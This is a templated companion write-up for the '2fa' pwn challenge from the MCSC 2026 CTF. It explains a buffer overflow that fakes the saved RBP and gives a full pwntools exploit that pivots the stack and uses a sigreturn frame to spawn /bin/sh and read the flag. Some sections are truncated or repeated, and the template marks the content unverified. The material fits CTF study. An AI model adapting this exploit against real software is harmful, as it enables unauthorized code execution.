# 2fa

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C5FDCD3A57B9657B`
> Repository: aymanbenayad/MCSC2026-CTF
> Original path: pwn/mfa/solve/README.md
> Source: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/mfa/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** MCSC 2026 CTF
**Difficulty:** 

## Description

Description: "nc HOST PORT" The file 2fa was provided.

## Concept

Description: "nc HOST PORT" The file 2fa was provided.

## Objective

Reproduce the documented solution for 2fa and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup

## Tools

netcat, python, pwntools, gdb, checksec, file

## Phases

### analysis: Writeup

In the first phase, there is a 32-byte buffer overflow, but we cannot modify the saved RIP. A check is performed before the function returns, and the overflow is not large enough to reach the saved RIP of the next function. However, we can control the saved RBP (we have a prior stack leak). The interesting part is how the program computes the saved RIP location for the next function: it uses saved_rbp + 8. If we overwrite the saved RBP with saved_rbp - 0x10, then write our target address in the

```python
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:  
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else: 
        return process([exe] + argv, *a, **kw)
    
def send_payload(payload):
    io.sendline(payload)
    return io.recvline()

def bytes_to_int(b: bytes) -> int:
    return int.from_bytes(b, 'big')

def unpack_ptr(ptr):
    if (len(ptr) < 8):
        ptr += (8 - len(ptr)) * b"\x00"
    return (u64(ptr))

gdbscript = '''
init-pwndbg
break *0x4011fd
c
'''.format(**locals())
exe = './2fa'   #CHANGE ME!!!!!!!!!!!!!!
elf = context.binary = ELF(exe, checksec=False)
context.log_level = 'warning'

io = start()
if (args.REMOTE):
    try:
        libc = ELF("./libc.so.6", checksec=False)
    except:
        libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)

else:
    libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
libcrops = ROP(libc)
rops = ROP(elf)
format_string = FmtStr(execute_fmt=send_payload, offset=12) #CHANGE OFFSET!!!!!!!!!!!!!!

io.sendafter(b":", 8*b"A")
io.recvuntil(b"AAAAAAAA")
leak = io.recvline().strip()
saved_rbp = unpack_ptr(leak)
print(hex(saved_rbp))
vuln = 0x4011ed
buf = saved_rbp - 0x218
leave = 0x401272
syscall = 0x401186
ret = 0x401016

payload = flat(
    0x0,
    saved_rbp-0x10,
    0x401362,
    0x0,
    b"\xed\x11\x40\x00\x00\x00\x00" #7Bytes
)
io.sendafter(b":", payload)
frame = SigreturnFrame()
frame.rdi = buf+8
frame.rsi = 0x0
frame.rdx = 0x0
frame.rax = 59
frame.rip = syscall
payload = flat(
    b"AAAAAA", #sets rax=15
    2*b"\x00",
    b"/bin/sh\x00",
    syscall,
    bytes(frame),
)
io.sendlineafter(b":", payload)
payload = flat(
    0x0,
    buf+8,
    leave
)
io.sendlineafter(b":", payload)
io.sendlineafter(b":", b"cat flag.txt")
io.interactive()
```

**Expected:** returns, and the overflow is not large enough to reach the saved RIP of the next function.

## Source

- Repository: `aymanbenayad/MCSC2026-CTF`
- Path: `pwn/mfa/solve/README.md`
- Commit: `5aa8c46c6475c32779b0983423874246b7aa6ff8`
- URL: https://github.com/aymanbenayad/MCSC2026-CTF/blob/5aa8c46c6475c32779b0983423874246b7aa6ff8/pwn/mfa/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
